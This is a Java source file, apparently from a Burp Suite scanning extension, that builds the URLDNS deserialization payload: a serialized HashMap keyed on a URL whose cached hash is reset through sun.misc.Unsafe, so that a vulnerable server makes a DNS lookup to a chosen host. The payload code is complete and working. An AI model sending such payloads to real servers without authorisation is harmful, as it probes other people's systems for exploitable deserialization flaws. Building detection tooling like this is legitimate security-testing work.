package com.b3xal.headeranalyzer.deser;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.InetAddress;
import java.net.URL;
import java.net.URLConnection;
import java.net.URLStreamHandler;
import java.util.HashMap;

/**
 * Builds the classic "URLDNS" deserialization oracle in pure JDK: a serialized
 * {@code HashMap<URL,String>} whose key's cached hashCode is reset to -1 after construction, so
 * {@code HashMap.readObject()} on the TARGET recomputes it via {@code URL.hashCode()}, which
 * resolves the host over real DNS. A callback proves only "this server deserializes our bytes
 * with an unfiltered ObjectInputStream", there is no reachable gadget class, no command, no RCE,
 * which is why {@link com.b3xal.headeranalyzer.analyzer.DeserializationOracleProbe} is allowed to
 * auto-fire where the PHP/Ruby exploitation chains (which always execute a real command) must not.
 * Public technique (see blog.paranoidsoftware.com/triggering-a-dns-lookup-using-java-
 * deserialization and ysoserial's {@code URLDNS} payload, credited in CREDITS.md as a methodology
 * reference), reimplemented independently against only JDK classes.
 */
public final class JavaUrlDnsBuilder {
    private JavaUrlDnsBuilder() {}

    /** Returns the serialized bytes (starting {@code AC ED 00 05}) for a {@code HashMap<URL,String>}
     * keyed on {@code http://<host>/}, or {@code null} if this JVM refuses the reflective hashCode
     * reset below (in which case the oracle must not be sent at all: without the reset, the
     * target's own deserialization would reuse the cached hashCode and never touch DNS, a
     * guaranteed false negative rather than an inconclusive result). */
    public static byte[] build(String host) {
        try {
            URLStreamHandler silent = new SilentHandler();
            @SuppressWarnings("deprecation")
            URL url = new URL(null, "http://" + host + "/", silent);
            HashMap<URL, String> map = new HashMap<>();
            // Computes+caches a hashCode now, via the silent handler, so no real DNS lookup
            // happens on our side during generation (the handler field is transient and will not
            // survive serialization, so the TARGET's own http handler resolves it for real).
            map.put(url, "quimera");
            if (!resetCachedHashCode(url)) return null;
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            try (ObjectOutputStream oos = new ObjectOutputStream(out)) {
                oos.writeObject(map);
            }
            return out.toByteArray();
        } catch (Exception ex) {
            return null;
        }
    }

    // URL.hashCode is a private field of java.net.URL, an EXPORTED but not OPENED java.base
    // package: plain Field.setAccessible(true) throws InaccessibleObjectException on JDK 17+
    // without a JVM-wide --add-opens flag that Burp's own launch does not set, so it cannot be
    // relied on here. sun.misc.Unsafe's field-offset write bypasses the reflective accessibility
    // check entirely instead of asking permission for it, the exact escape hatch ysoserial itself
    // depends on via the third-party com.nqzero.permit library. This is the same trick without
    // bundling that library: sun.misc.Unsafe ships inside every JDK and jdk.unsupported
    // specifically keeps it reflectively reachable for this kind of legacy use.
    private static boolean resetCachedHashCode(URL url) {
        try {
            Field theUnsafe = sun.misc.Unsafe.class.getDeclaredField("theUnsafe");
            theUnsafe.setAccessible(true);
            sun.misc.Unsafe unsafe = (sun.misc.Unsafe) theUnsafe.get(null);
            Field hashCodeField = URL.class.getDeclaredField("hashCode");
            long offset = unsafe.objectFieldOffset(hashCodeField);
            unsafe.putInt(url, offset, -1);
            return true;
        } catch (Exception ex) {
            return false;
        }
    }

    private static final class SilentHandler extends URLStreamHandler {
        @Override protected URLConnection openConnection(URL u) throws IOException { return null; }
        @Override protected synchronized InetAddress getHostAddress(URL u) { return null; }
    }
}
